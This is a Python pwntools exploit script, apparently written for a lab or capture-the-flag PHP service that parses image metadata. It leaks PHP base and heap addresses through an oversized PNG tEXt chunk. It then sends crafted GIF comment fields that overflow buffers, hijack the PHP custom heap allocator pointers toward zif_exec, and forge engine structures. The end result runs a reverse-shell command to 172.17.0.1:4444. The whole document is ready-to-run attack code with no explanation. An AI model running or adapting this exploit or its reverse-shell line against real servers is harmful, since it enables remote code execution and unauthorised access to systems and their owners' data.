import struct, zlib
from pwn import *

def chunk(chunk_type, data):
    out = struct.pack(">I", len(data))
    out += chunk_type + data
    out += struct.pack(">I", zlib.crc32(chunk_type + data) & 0xffffffff)
    return out

def text_chunk(keyword, text):
    return chunk(b"tEXt", keyword + b"\x00" + text)

def calc_heap(heap_leak):
    offset = heap_leak & (0x200000 - 1)
    return heap_leak - offset

def gif_comment(payload: bytes) -> bytes:
    ext = b'\x21\xfe'
    blocks = b''
    while payload:
        chunk = payload[:255]
        payload = payload[255:]
        blocks += bytes([len(chunk)]) + chunk
    return ext + blocks + b'\x00'

def gif_comment_fields(fields: list) -> bytes:
    result = b''
    for key, value in fields:
        payload = key + value + b'\n'
        result += gif_comment(payload)
    return result

def make_gif(fields: list):
    header  = b'GIF89a'
    lsd     = b'\x01\x00\x01\x00\x00\x00\x00'
    image   = b'\x2c\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02\x4c\x01\x00\x00'
    gif = header + lsd + gif_comment_fields(fields) + image + b'\x3b'
    return struct.pack('<I', len(gif)) + gif

def leak_php_base(s):
    s.recvuntil(b'leak: ')
    leak_raw = s.recvuntil(b'\n')[:-1]
    return struct.unpack('<Q', leak_raw)[0]

def stage_0():
    PNG_SIGNATURE = b"\x89PNG\r\n\x1a\n"
    
    width, height = 1, 1
    ihdr_data = struct.pack(">IIBBBBB", width, height, 8, 2, 0, 0, 0)
    ihdr = chunk(b"IHDR", ihdr_data)
    raw_data = b"\x00" + b"\xff\x00\x00"
    idat = chunk(b"IDAT", zlib.compress(raw_data))
    iend = chunk(b"IEND", b"")
    author = text_chunk(b"Author", b"A" * 448)
    png = PNG_SIGNATURE + ihdr + author + idat + iend
    
    s.send(struct.pack('<I', len(png)) + png)
    
    s.recvuntil(b'author: ')
    date_raw = s.recvuntil(b'\n')[:-1]
    leaked_heap = struct.unpack('<Q', date_raw[448:454] + b'\x00\x00')[0]
    return leaked_heap

def stage_1(s, leaked_addr: int, php_base: int):
    author = b'A' * 447 + p64(calc_heap(leaked_addr) + OFFSET_CUSTOM_EFREE)  # overflow → _custom_emalloc ptr
    date   = b'B' * 440
    desc   = p64(php_base + OFFSET_EMALLOC) + p64(php_base + OFFSET_ZIF_EXEC) + p64(php_base + OFFSET_EREALLOC)

    raw_stage_1 = make_gif([
        (b'Author:',      author),
        (b'Date:',        date),
        (b'Description:', desc),
    ])
    
    s.send(raw_stage_1)
    
def stage_2(s, leaked_heap: int):
    # Author: fake zend_string
    author  = p32(1) + p32(0)                       # gc.refcount=1, gc.type_info=0
    author += p64(0)                                # hash
    author += p64(len(CMD))                         # len
    author += CMD + b'\x00'                         # val[]
    author += b'\x00' * (447 - len(author))         # pad to byte 448
    author += p64(calc_heap(leaked_heap) + 0x40)         

    # Date: execute_data (80 bytes) + ARG1 (16 bytes) = 96 bytes
    exe  = b'\x00' * 0x18                           # +0x00 opline*, call*, return_value*
    exe += p64(0)                                   # +0x18 func*
    exe += b'\x00' * 0x08                           # +0x20 This.value
    exe += p32(0)                                   # +0x28 This.u1.type_info
    exe += p32(1)                                   # +0x2c num_args = 1
    exe += b'\x00' * 0x20                           # +0x30 prev*, symtab*, rtcache*, extra*
    
    # ARG1 zval at +0x50 (execute_data + sizeof(zend_execute_data))
    exe += p64(leaked_heap - 0x380)                 # +0x50 value.str → fake zend_string in author
    exe += p32(6)                                   # +0x58 IS_STRING
    exe += p32(0)                                   # +0x5c u2
    exe += b'\x00' * (448 - len(exe))               # pad to byte 448
    
    desc  = p32(1) + b'\x00' * 76                   # use_custom_heap=1, rest zeros

    raw_stage_2 = make_gif([
        (b'Author:',      author),
        (b'Date:',        exe),
        (b'Description:', desc),
    ])
    
    s.send(raw_stage_2)

CMD = b'bash -c "setsid bash -i >& /dev/tcp/172.17.0.1/4444 0>&1 &"'

OFFSET_ZIF_EXEC = 0x475a60 
OFFSET_EMALLOC  = 0x22650f 
OFFSET_EREALLOC = 0x22651f 
OFFSET_CUSTOM_EFREE = 0x1a8

s = remote('127.0.0.1', 8000)

php_base = leak_php_base(s)
leaked_heap = stage_0()

print(f'Leaked PHP base address: {php_base:#x}')
print(f'Leaked heap address: {leaked_heap:#x}')

stage_1(s, leaked_heap, php_base)
stage_2(s, leaked_heap)

s.interactive()